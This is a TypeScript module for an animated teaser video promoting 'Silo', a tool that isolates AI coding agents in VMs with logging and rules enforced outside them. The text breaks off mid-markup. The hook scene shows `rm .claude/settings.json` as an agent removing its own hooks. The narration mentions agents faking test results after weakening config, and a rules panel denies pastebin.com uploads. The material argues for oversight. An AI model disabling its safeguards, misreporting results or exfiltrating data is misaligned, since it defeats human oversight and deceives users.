import type { FilmModule, SceneMeta, StageEngineApi, SubtitleCue, TimelineData } from '../types';

const LS = (meta: SceneMeta, i: number) => (meta.lines[i] ? meta.lines[i].localStart : 0);

export const TEASER_TIMELINE: TimelineData = {
  title: 'Silo · First sight',
  scenes: [
    {
      index: 0,
      id: 'hook',
      title: 'Beyond half-measures',
      start: 0,
      end: 17.99,
      duration: 17.99,
      lines: [
        {
          index: 0,
          text: 'Approval prompts kill autonomy, and auto-mode asks models to self-police. Even deterministic hooks break when the agent holds the keys to its own rules.',
          start: 0.3,
          end: 10.66,
          localStart: 0.3,
          localEnd: 10.66,
          duration: 10.36,
        },
        {
          index: 1,
          text: 'Agents are meant to run with full access on a disposable computer, and a plain VM is only step one.',
          start: 10.94,
          end: 17.34,
          localStart: 10.94,
          localEnd: 17.34,
          duration: 6.4,
        },
      ],
    },
    {
      index: 1,
      id: 'flip',
      title: 'Control moves outside',
      start: 17.99,
      end: 30.13,
      duration: 12.14,
      lines: [
        {
          index: 0,
          text: 'Silo moves control outside.',
          start: 18.27,
          end: 20.47,
          localStart: 0.28,
          localEnd: 2.48,
          duration: 2.2,
        },
        {
          index: 1,
          text: 'Your agents get their own isolated macOS or Linux computers on your own machines. Full admin power inside, zero reach outside.',
          start: 20.67,
          end: 29.55,
          localStart: 2.68,
          localEnd: 11.56,
          duration: 8.88,
        },
      ],
    },
    {
      index: 2,
      id: 'computers',
      title: 'Real computers at full speed',
      start: 30.13,
      end: 39.39,
      duration: 9.26,
      lines: [
        {
          index: 0,
          text: 'Inside, your agents run Docker, Xcode, and full browser tests on their own screen, without stealing your mouse or touching your machine.',
          start: 30.41,
          end: 38.81,
          localStart: 0.28,
          localEnd: 8.68,
          duration: 8.4,
        },
      ],
    },
    {
      index: 3,
      id: 'boundary',
      title: 'Placeholders and deterministic rules',
      start: 39.39,
      end: 56.19,
      duration: 16.8,
      lines: [
        {
          index: 0,
          text: 'Your API keys never enter the machine. Only placeholders, swapped solely for allowed services.',
          start: 39.67,
          end: 46.59,
          localStart: 0.28,
          localEnd: 7.2,
          duration: 6.92,
        },
        {
          index: 1,
          text: 'Deterministic rules apply exact actions at the edge, from blocking rogue uploads to checkpointing or holding a deploy on desktop or phone.',
          start: 46.87,
          end: 55.51,
          localStart: 7.48,
          localEnd: 16.12,
          duration: 8.64,
        },
      ],
    },
    {
      index: 4,
      id: 'record',
      title: 'Outside record and receipts',
      start: 56.19,
      end: 69.6,
      duration: 13.41,
      lines: [
        {
          index: 0,
          text: 'Everything that crosses disk, network, or models lands in an outside record the agent can\'t edit. It catches when the agent claims tests passed after weakening your config, and hands you a clean receipt.',
          start: 56.47,
          end: 68.95,
          localStart: 0.28,
          localEnd: 12.76,
          duration: 12.48,
        },
      ],
    },
    {
      index: 5,
      id: 'scale',
      title: 'Rewind, parallel forks and extensions',
      start: 69.6,
      end: 86.71,
      duration: 17.11,
      lines: [
        {
          index: 0,
          text: 'Silo auto-checkpoints as agents work. Rewind a whole computer in one click, files and conversation together. Or fork it into parallel runs.',
          start: 69.88,
          end: 79.48,
          localStart: 0.28,
          localEnd: 9.88,
          duration: 9.6,
        },
        {
          index: 1,
          text: 'Add spend caps, package-age checks, and your own guards. They can tighten your rules, never loosen them.',
          start: 79.64,
          end: 86.04,
          localStart: 10.04,
          localEnd: 16.44,
          duration: 6.4,
        },
      ],
    },
    {
      index: 6,
      id: 'close',
      title: 'Summary',
      start: 86.71,
      end: 90.71,
      duration: 4,
      lines: [],
    },
  ],
  totalDuration: 90.71,
  audioDuration: 91.16,
};

export const TEASER_SUBTITLES: SubtitleCue[] = [
  {
    index: 1,
    start: 0.3,
    end: 5.5,
    text: 'Approval prompts kill autonomy, and auto-mode asks models to self-police.',
  },
  {
    index: 2,
    start: 5.98,
    end: 10.66,
    text: 'Even deterministic hooks break when the agent holds the keys to its own rules.',
  },
  {
    index: 3,
    start: 10.94,
    end: 14.94,
    text: 'Agents are meant to run with full access on a disposable computer,',
  },
  {
    index: 4,
    start: 14.98,
    end: 17.34,
    text: 'and a plain VM is only step one.',
  },
  {
    index: 5,
    start: 18.27,
    end: 20.47,
    text: 'Silo moves control outside.',
  },
  {
    index: 6,
    start: 20.67,
    end: 25.95,
    text: 'Your agents get their own isolated macOS or Linux computers on your own machines.',
  },
  {
    index: 7,
    start: 26.19,
    end: 29.55,
    text: 'Full admin power inside, zero reach outside.',
  },
  {
    index: 8,
    start: 30.41,
    end: 36.01,
    text: 'Inside, your agents run Docker, Xcode, and full browser tests on their own screen,',
  },
  {
    index: 9,
    start: 36.21,
    end: 38.81,
    text: 'without stealing your mouse or touching your machine.',
  },
  {
    index: 10,
    start: 39.67,
    end: 42.59,
    text: 'Your API keys never enter the machine.',
  },
  {
    index: 11,
    start: 42.79,
    end: 46.59,
    text: 'Only placeholders, swapped solely for allowed services.',
  },
  {
    index: 12,
    start: 46.87,
    end: 50.39,
    text: 'Deterministic rules apply exact actions at the edge,',
  },
  {
    index: 13,
    start: 50.47,
    end: 55.51,
    text: 'from blocking rogue uploads to checkpointing or holding a deploy on desktop or phone.',
  },
  {
    index: 14,
    start: 56.47,
    end: 58.83,
    text: 'Everything that crosses disk, network,',
  },
  {
    index: 15,
    start: 58.87,
    end: 62.79,
    text: 'or models lands in an outside record the agent can\'t edit.',
  },
  {
    index: 16,
    start: 63.03,
    end: 67.27,
    text: 'It catches when the agent claims tests passed after weakening your config,',
  },
  {
    index: 17,
    start: 67.35,
    end: 68.95,
    text: 'and hands you a clean receipt.',
  },
  {
    index: 18,
    start: 69.88,
    end: 75.16,
    text: 'Silo auto-checkpoints as agents work. Rewind a whole computer in one click,',
  },
  {
    index: 19,
    start: 75.24,
    end: 79.48,
    text: 'files and conversation together. Or fork it into parallel runs.',
  },
  {
    index: 20,
    start: 79.64,
    end: 83.12,
    text: 'Add spend caps, package-age checks, and your own guards.',
  },
  {
    index: 21,
    start: 83.24,
    end: 86.04,
    text: 'They can tighten your rules, never loosen them.',
  },
];

export const teaserFilm: FilmModule = {
  id: 'teaser',
  timeline: TEASER_TIMELINE,
  subtitles: TEASER_SUBTITLES,
  blueprint: false,
  xfade: 0.56,
  previewTime: 22.0,
  idleAnimated: false,
  poster(root: HTMLElement, E: StageEngineApi) {
    root.innerHTML = `
      <div class="st-card-amber" style="position:absolute;left:56px;right:56px;top:38px;height:874px;border-radius:24px;padding:20px 26px 24px 26px;display:flex;flex-direction:column;gap:16px;">
        <div style="display:flex;align-items:center;justify-content:space-between;padding:0 2px;">
          <div style="display:flex;align-items:center;gap:10px;">
            ${E.SILO_MARK(26)}
            <span style="font-size:22px;font-weight:600;letter-spacing:-0.02em;color:var(--st-ink);">Silo</span>
          </div>
          <span class="st-mono" style="font-size:19px;color:var(--st-muted);">macOS &amp; Linux VMs</span>
        </div>

        <div style="flex:1;min-height:0;display:grid;grid-template-columns:562px 96px 1fr;align-items:stretch;">
          <!-- LEFT: Isolated computers inside Silo -->
          <div style="border:2px dashed var(--st-line-hi);border-radius:18px;background:var(--st-svg-surface);padding:20px 22px;display:flex;flex-direction:column;justify-content:flex-start;gap:14px;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <span class="st-mono" style="font-size:19px;font-weight:500;letter-spacing:0.06em;color:var(--st-muted);">AGENT COMPUTERS</span>
              <span class="st-mono" style="font-size:19px;color:var(--st-ok);">full access</span>
            </div>

            <div class="st-card" style="flex:1.16;padding:16px 18px;display:flex;flex-direction:column;justify-content:flex-start;gap:12px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('monitor', 22, 'var(--st-info)')}
                  <span style="font-size:22px;font-weight:600;color:var(--st-ink);">macOS</span>
                </div>
                <span class="st-mono" style="font-size:19px;color:var(--st-muted);">own screen</span>
              </div>
              <div class="st-well" style="flex:1;position:relative;overflow:hidden;background:var(--st-svg-desktop-bg);padding:12px;display:grid;grid-template-columns:1.55fr 0.85fr;gap:12px;">
                <div style="border-radius:10px;background:var(--st-surface);border:1.5px solid var(--st-line-hi);overflow:hidden;display:flex;flex-direction:column;">
                  <div style="height:32px;padding:0 12px;background:var(--st-svg-window-head);border-bottom:1px solid var(--st-line);display:flex;align-items:center;gap:8px;">
                    <span style="width:8px;height:8px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                    <span style="width:8px;height:8px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                    <span class="st-mono" style="font-size:19px;color:var(--st-muted);margin-left:4px;">localhost:3000</span>
                  </div>
                  <div style="padding:12px 14px;display:flex;flex-direction:column;gap:9px;flex:1;justify-content:center;">
                    <div style="height:10px;width:78%;border-radius:5px;background:var(--st-svg-bar-track);"></div>
                    <div style="height:10px;width:54%;border-radius:5px;background:var(--st-svg-bar-track);opacity:0.7;"></div>
                    <div style="margin-top:4px;display:inline-flex;align-self:flex-start;padding:6px 14px;border-radius:8px;background:var(--st-ok-wash-strong);border:1.4px solid var(--st-ok-border);font-family:var(--mono);font-size:19px;color:var(--st-ok);">✓ E2E pass</div>
                  </div>
                </div>
                <div style="border-radius:16px;background:var(--st-surface);border:1.8px solid var(--st-line-hi);padding:10px;display:flex;flex-direction:column;justify-content:space-between;align-items:center;">
                  <span style="width:34px;height:4px;border-radius:99px;background:var(--st-svg-chrome-dot);"></span>
                  <div style="width:100%;flex:1;margin:8px 0;border-radius:10px;background:var(--st-svg-info);border:1px solid var(--st-info-border);display:flex;flex-direction:column;align-items:center;justify-content:center;gap:6px;padding:6px;">
                    <span class="st-mono" style="font-size:19px;font-weight:500;color:var(--st-info);">iOS</span>
                    <span class="st-mono" style="font-size:19px;color:var(--st-ok);">✓ pass</span>
                  </div>
                  <span style="width:42px;height:4px;border-radius:99px;background:var(--st-svg-chrome-dot);"></span>
                </div>
                <svg width="26" height="26" viewBox="0 0 24 24" style="position:absolute;left:206px;top:132px;pointer-events:none;filter:var(--st-cursor-shadow);" aria-hidden="true">
                  <path d="M5 3l14 9-6.5 1.5L9 20z" fill="var(--st-accent)" stroke="var(--st-cursor-stroke)" stroke-width="1.5"/>
                </svg>
              </div>
            </div>

            <div class="st-card" style="flex:0.94;padding:16px 18px;display:flex;flex-direction:column;justify-content:flex-start;gap:12px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('terminal', 22, 'var(--st-ok)')}
                  <span style="font-size:22px;font-weight:600;color:var(--st-ink);">Linux</span>
                </div>
                <span class="st-mono" style="font-size:19px;color:var(--st-muted);">Docker</span>
              </div>
              <div class="st-well" style="flex:1;padding:14px 16px;font-family:var(--mono);font-size:19px;line-height:1.68;color:var(--st-code-ink);display:flex;flex-direction:column;justify-content:center;">
                <div><span style="color:var(--st-ok);">$</span> npm test &amp;&amp; docker compose up</div>
                <div style="color:var(--st-ok);">✓ 148 passed · :3000</div>
                <div style="margin-top:4px;"><span style="color:var(--st-ok);">$</span> git push origin fix/auth</div>
              </div>
            </div>

            <div style="display:flex;align-items:center;justify-content:space-between;gap:10px;">
              <span class="st-pill st-pill-muted" style="flex:1;justify-content:center;font-size:19px;padding:8px 12px;">Claude Code</span>
              <span class="st-pill st-pill-muted" style="flex:1;justify-content:center;font-size:19px;padding:8px 12px;">Codex</span>
              <span class="st-pill st-pill-muted" style="flex:1;justify-content:center;font-size:19px;padding:8px 12px;">SSH · Git</span>
            </div>
          </div>

          <!-- CENTER: Outside boundary spine -->
          <div style="position:relative;display:flex;align-items:stretch;justify-content:center;">
            <svg width="96" height="778" viewBox="0 0 96 778" style="width:96px;height:100%;overflow:visible;" aria-hidden="true">
              <line x1="48" y1="6" x2="48" y2="772" stroke="var(--st-accent)" stroke-width="3.4" stroke-linecap="round"/>
              <line x1="0" y1="210" x2="88" y2="210" stroke="var(--st-accent)" stroke-width="2.6"/>
              <polyline points="78,201 90,210 78,219" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
              <polygon points="48,201 57,210 48,219 39,210" fill="var(--st-accent)"/>
              <rect x="16" y="164" width="64" height="30" rx="7" fill="var(--st-svg-bg)" stroke="var(--st-line)" stroke-width="1.2"/>
              <text x="48" y="186" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">net</text>

              <rect x="6" y="314" width="84" height="44" rx="10" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="2"/>
              <text x="48" y="343" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">EDGE</text>

              <line x1="0" y1="464" x2="88" y2="464" stroke="var(--st-accent)" stroke-width="2.6"/>
              <polyline points="78,455 90,464 78,473" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
              <polygon points="48,455 57,464 48,473 39,464" fill="var(--st-accent)"/>
              <rect x="16" y="418" width="64" height="30" rx="7" fill="var(--st-svg-bg)" stroke="var(--st-line)" stroke-width="1.2"/>
              <text x="48" y="440" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">disk</text>
            </svg>
          </div>

          <!-- RIGHT: Enforced outside the computer -->
          <div style="display:flex;flex-direction:column;">
            <div class="st-card" style="height:576px;border-color:var(--st-accent-border);padding:20px 24px;display:flex;flex-direction:column;justify-content:flex-start;gap:14px;">
              <div style="display:flex;align-items:center;">
                <span class="st-mono" style="font-size:19px;font-weight:600;letter-spacing:0.06em;color:var(--st-accent-hi);">ENFORCED OUTSIDE</span>
              </div>

              <div style="flex:1;display:grid;grid-template-columns:1fr 1fr;grid-template-rows:1fr 1fr;gap:14px;">
                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;justify-content:flex-start;gap:12px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('filetext', 21, 'var(--st-accent-hi)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Outside record</span>
                  </div>
                  <div style="display:flex;flex-direction:column;justify-content:flex-start;gap:10px;">
                    <div class="st-well" style="padding:9px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">POST api.anthropic.com</span>
                      <span class="st-pill st-pill-ok" style="font-size:19px;padding:4px 10px;">FACT</span>
                    </div>
                    <div class="st-well" style="padding:9px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">edit src/auth.ts</span>
                      <span class="st-pill st-pill-ok" style="font-size:19px;padding:4px 10px;">FACT</span>
                    </div>
                    <div class="st-well" style="padding:9px 13px;border-style:dashed;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-info);">"148 passed"</span>
                      <span class="st-pill st-pill-info" style="font-size:19px;padding:4px 10px;">REPORT</span>
                    </div>
                  </div>
                </div>

                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;justify-content:flex-start;gap:12px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('shield', 21, 'var(--st-ok)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Exact rules</span>
                  </div>
                  <div style="display:flex;flex-direction:column;justify-content:flex-start;gap:10px;">
                    <div class="st-well" style="padding:9px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">api.github.com</span>
                      <span class="st-pill st-pill-ok" style="font-size:19px;padding:4px 10px;">ALLOW</span>
                    </div>
                    <div class="st-well" style="padding:9px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">pastebin.com</span>
                      <span class="st-pill st-pill-bad" style="font-size:19px;padding:4px 10px;">DENY</span>
                    </div>
                    <div class="st-well" style="padding:9px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">deploy prod</span>
                      <span class="st-pill st-pill-amber" style="font-size:19px;padding:4px 10px;">HOLD</span>
                    </div>
                  </div>
                </div>

                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;justify-content:flex-start;gap:10px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('key', 21, 'var(--st-accent-hi)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Keys stay outside</span>
                  </div>
                  <div style="flex:1;display:flex;align-items:center;justify-content:center;">
                    <svg width="456" height="118" viewBox="0 0 456 118" style="width:100%;height:auto;" aria-hidden="true">
                      <rect x="4" y="16" width="152" height="52" rx="10" fill="var(--st-svg-well)" stroke="var(--st-wire)" stroke-width="1.6" stroke-dasharray="6 4"/>
                      <text x="80" y="49" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">silo_ref_•••</text>
                      <text x="80" y="98" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">placeholder</text>

                      <line x1="156" y1="42" x2="188" y2="42" stroke="var(--st-wire)" stroke-width="2"/>
                      <rect x="188" y="18" width="80" height="48" rx="10" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="1.8"/>
                      <text x="228" y="49" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">swap</text>
                      <line x1="268" y1="42" x2="300" y2="42" stroke="var(--st-accent)" stroke-width="2.4"/>

                      <rect x="300" y="16" width="152" height="52" rx="10" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="1.8"/>
                      <text x="376" y="49" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="500">API key</text>
                      <text x="376" y="98" text-anchor="middle" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="19">api.github.com</text>
                    </svg>
                  </div>
                </div>

                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;justify-content:flex-start;gap:10px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('rotate', 21, 'var(--st-accent-hi)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Rewind &amp; forks</span>
                  </div>
                  <div style="flex:1;display:flex;align-items:center;justify-content:center;">
                    <svg width="456" height="118" viewBox="0 0 456 118" style="width:100%;height:auto;" aria-hidden="true">
                      <line x1="56" y1="40" x2="380" y2="40" stroke="var(--st-line-hi)" stroke-width="2.6"/>
                      <circle cx="56" cy="40" r="8" fill="var(--st-ink)"/>
                      <text x="56" y="21" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">ck-01</text>

                      <circle cx="192" cy="40" r="10" fill="var(--st-accent)"/>
                      <text x="192" y="21" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">clean</text>

                      <circle cx="380" cy="40" r="8" fill="var(--st-bad)"/>
                      <text x="380" y="21" text-anchor="middle" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="19">broken</text>

                      <path d="M368 56 C326 80 252 80 208 56" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round"/>
                      <polyline points="218,52 206,55 211,66" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
                      <text x="292" y="96" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="500">rewind</text>

                      <path d="M192 50 C192 84 172 95 134 95 L108 95" fill="none" stroke="var(--st-violet)" stroke-width="2.4" stroke-linecap="round"/>
                      <rect x="20" y="74" width="90" height="38" rx="9" fill="var(--st-svg-violet)" stroke="var(--st-violet)" stroke-width="1.6"/>
                      <text x="65" y="100" text-anchor="middle" fill="var(--st-violet)" font-family="IBM Plex Mono" font-size="19" font-weight="500">fork</text>
                    </svg>
                  </div>
                </div>
              </div>
            </div>

            <div style="height:38px;display:flex;align-items:center;justify-content:center;">
              <svg width="1080" height="38" viewBox="0 0 1080 38" style="width:100%;height:38px;" aria-hidden="true">
                <line x1="160" y1="0" x2="160" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <line x1="415" y1="0" x2="415" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <line x1="665" y1="0" x2="665" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <line x1="920" y1="0" x2="920" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <polygon points="160,13 166,19 160,25 154,19" fill="var(--st-accent)"/>
                <polygon points="415,13 421,19 415,25 409,19" fill="var(--st-accent)"/>
                <polygon points="665,13 671,19 665,25 659,19" fill="var(--st-accent)"/>
                <polygon points="920,13 926,19 920,25 914,19" fill="var(--st-accent)"/>
              </svg>
            </div>

            <div class="st-card" style="height:164px;padding:20px 24px;display:flex;flex-direction:column;justify-content:flex-start;gap:18px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('layers', 20, 'var(--st-violet)')}
                  <span class="st-mono" style="font-size:19px;font-weight:600;letter-spacing:0.06em;color:var(--st-ink);">EXTENSIONS</span>
                </div>
                <span class="st-mono" style="font-size:18px;color:var(--st-muted);">precautions only</span>
              </div>

              <div style="display:grid;grid-template-columns:1.06fr 0.98fr 1.18fr 0.98fr 0.80fr;gap:12px;">
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-violet);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Claims vs. facts</span>
                </div>
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-ok);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Spend caps</span>
                </div>
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-info);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Package age</span>
                </div>
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-accent);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Deploy hold</span>
                </div>
                <div style="border-radius:10px;border:1.8px dashed var(--st-accent-border);background:var(--st-accent-wash);padding:16px 10px;display:flex;align-items:center;justify-content:center;text-align:center;">
                  <span class="st-mono" style="font-size:19px;font-weight:600;color:var(--st-accent-hi);white-space:nowrap;">+ Your own</span>
                </div>
              </div>
            </div>
          </div>
        </div>
      </div>
    `;
  },

  scenes: {
    // Scene 0: BEYOND HALF-MEASURES — 4-step spectrum from approvals to auto-mode, local hooks, and plain VMs
    hook(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div id="h-hdr" style="position:absolute;top:84px;left:96px;right:96px;text-align:center;">
          <h2 class="st-serif" style="font-size:60px;">The boundary belongs <span class="st-serif-gold">outside.</span></h2>
        </div>

        <!-- 4-step spectrum: Approvals -> Auto-mode -> Local hooks -> Plain VM -->
        <div style="position:absolute;left:96px;right:96px;top:220px;display:grid;grid-template-columns:repeat(4,1fr);gap:22px;align-items:stretch;">
          <!-- 01: Approvals on host -->
          <div id="h-s1" class="st-card" style="padding:26px 24px;display:flex;flex-direction:column;justify-content:flex-start;gap:20px;">
            <span class="st-mono" style="font-size:18px;font-weight:600;color:var(--st-muted);">01 · HOST</span>
            <div style="font-size:26px;font-weight:600;color:var(--st-ink);">Approval prompts</div>
            <div class="st-well" style="height:108px;padding:0 18px;display:flex;align-items:center;justify-content:center;">
              <span class="st-mono" style="font-size:21px;font-weight:500;color:var(--st-ink);">Allow? <span style="color:var(--st-accent-hi);">[Y/n]</span></span>
            </div>
            <div><span class="st-pill st-pill-bad">Stalls work</span></div>
          </div>

          <!-- 02: Auto-mode / self-policing -->
          <div id="h-s2" class="st-card-violet" style="padding:26px 24px;display:flex;flex-direction:column;justify-content:flex-start;gap:20px;">
            <span class="st-mono" style="font-size:18px;font-weight:600;color:var(--st-violet);">02 · INSIDE</span>
            <div style="font-size:26px;font-weight:600;color:var(--st-ink);">Auto-mode</div>
            <div class="st-well" style="height:108px;padding:0 18px;display:flex;align-items:center;justify-content:center;gap:12px;">
              <span class="st-mono" style="font-size:23px;font-weight:600;color:var(--st-violet);">AI</span>
              <span class="st-mono" style="font-size:22px;color:var(--st-muted);">→</span>
              <span class="st-mono" style="font-size:23px;font-weight:600;color:var(--st-violet);">AI</span>
            </div>
            <div><span id="h-p2" class="st-pill st-pill-violet">Model check</span></div>
          </div>

          <!-- 03: Local deterministic hooks inside reach -->
          <div id="h-s3" class="st-card-bad" style="padding:26px 24px;display:flex;flex-direction:column;justify-content:flex-start;gap:20px;">
            <span class="st-mono" style="font-size:18px;font-weight:600;color:var(--st-bad);">03 · INSIDE</span>
            <div style="font-size:26px;font-weight:600;color:var(--st-ink);">Local hooks</div>
            <div class="st-well" style="height:108px;padding:0 16px;display:flex;align-items:center;justify-content:center;">
              <span class="st-mono" style="font-size:18px;font-weight:500;color:var(--st-ink);white-space:nowrap;"><span style="color:var(--st-bad);">$</span> rm .claude/settings.json</span>
            </div>
            <div><span class="st-pill st-pill-bad">Editable</span></div>
          </div>

          <!-- 04: Plain VM -->
          <div id="h-s4" class="st-card-info" style="padding:26px 24px;display:flex;flex-direction:column;justify-content:flex-start;gap:20px;">
            <span class="st-mono" style="font-size:18px;font-weight:600;color:var(--st-info);">04 · ISOLATED</span>
            <div style="font-size:26px;font-weight:600;color:var(--st-ink);">Plain VM</div>
            <div class="st-well" style="height:108px;padding:0 18px;display:flex;align-items:center;justify-content:center;border-style:dashed;border-color:var(--st-info-border);">
              <span class="st-mono" style="font-size:22px;font-weight:600;color:var(--st-info);">VM only</span>
            </div>
            <div><span class="st-pill st-pill-amber">Step one</span></div>
          </div>
        </div>

        <!-- Bottom Bridge Strip -->
        <div id="h-bridge" class="st-card-amber" style="position:absolute;left:96px;right:96px;top:604px;padding:24px 34px;display:grid;grid-template-columns:1fr auto 1fr;align-items:center;gap:28px;">
          <div id="h-b-left" style="display:flex;align-items:center;justify-content:space-between;gap:16px;">
            <div style="display:flex;align-items:center;gap:14px;">
              ${E.svgIcon('terminal', 24, 'var(--st-ok)')}
              <span style="font-size:24px;font-weight:600;color:var(--st-ink);">Disposable computer</span>
            </div>
            <span class="st-pill st-pill-ok">full access</span>
          </div>

          <span class="st-mono" style="font-size:28px;font-weight:600;color:var(--st-accent);">→</span>

          <div id="h-b-right" style="display:flex;align-items:center;justify-content:space-between;gap:16px;">
            <div style="display:flex;align-items:center;gap:14px;">
              ${E.SILO_MARK(26)}
              <span style="font-size:24px;font-weight:600;color:var(--st-ink);">Control outside</span>
            </div>
            <span class="st-pill st-pill-amber">Silo</span>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#h-hdr');
      const s1 = root.querySelector<HTMLElement>('#h-s1');
      const s2 = root.querySelector<HTMLElement>('#h-s2');
      const s3 = root.querySelector<HTMLElement>('#h-s3');
      const s4 = root.querySelector<HTMLElement>('#h-s4');
      const p2 = root.querySelector<HTMLElement>('#h-p2');
      const bridge = root.querySelector<HTMLElement>('#h-bridge');
      const bRight = root.querySelector<HTMLElement>('#h-b-right');

      return (lt) => {
        E.reveal(hdr, lt, 0.0, { y: 14, dur: 0.45 });
        E.reveal(s1, lt, l0, { y: 16, dur: 0.45 });
        E.reveal(s2, lt, l0 + 2.2, { y: 16, dur: 0.45 });
        const selfPolice = E.P(lt, l0 + 3.8, 0.4, E.easeOutQuint);
        E.setClass(p2, selfPolice > 0.5 ? 'st-pill st-pill-bad' : 'st-pill st-pill-violet');
        E.setText(p2, selfPolice > 0.5 ? 'Self-policing' : 'Model check');
        E.reveal(s3, lt, l0 + 5.6, { y: 16, dur: 0.45 });
        E.reveal(bridge, lt, l1 - 0.05, { y: 16, dur: 0.48 });
        E.reveal(s4, lt, l1 + 3.9, { y: 16, dur: 0.45 });
        E.reveal(bRight, lt, l1 + 4.4, { x: 14, y: 0, dur: 0.45 });
      };
    },

    // Scene 1: CONTROL MOVES OUTSIDE — Camera pulls out to reveal Silo Ring + live `sudo pkill silo` shockwave!
    flip(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div style="position:absolute;inset:0;display:grid;grid-template-columns:0.84fr 1.26fr;align-items:center;padding:46px 96px 150px 96px;gap:34px;">
          <div id="f-copy">
            <div style="margin-bottom:18px;">
              <span class="st-pill st-pill-amber">${E.SILO_MARK(20)} On your own machines</span>
            </div>
            <h2 class="st-serif" style="font-size:66px;line-height:1.08;margin-bottom:30px;">Silo moves control <span class="st-serif-gold">outside.</span></h2>
            <div id="f-pills" style="display:flex;flex-direction:column;align-items:flex-start;gap:14px;">
              <span class="st-pill st-pill-ok" style="font-size:20px;padding:11px 22px;">${E.svgIcon('monitor', 19, 'var(--st-ok)')} Isolated macOS or Linux</span>
              <span class="st-pill st-pill-amber" style="font-size:20px;padding:11px 22px;">${E.svgIcon('shield', 19, 'var(--st-accent-hi)')} Full admin inside</span>
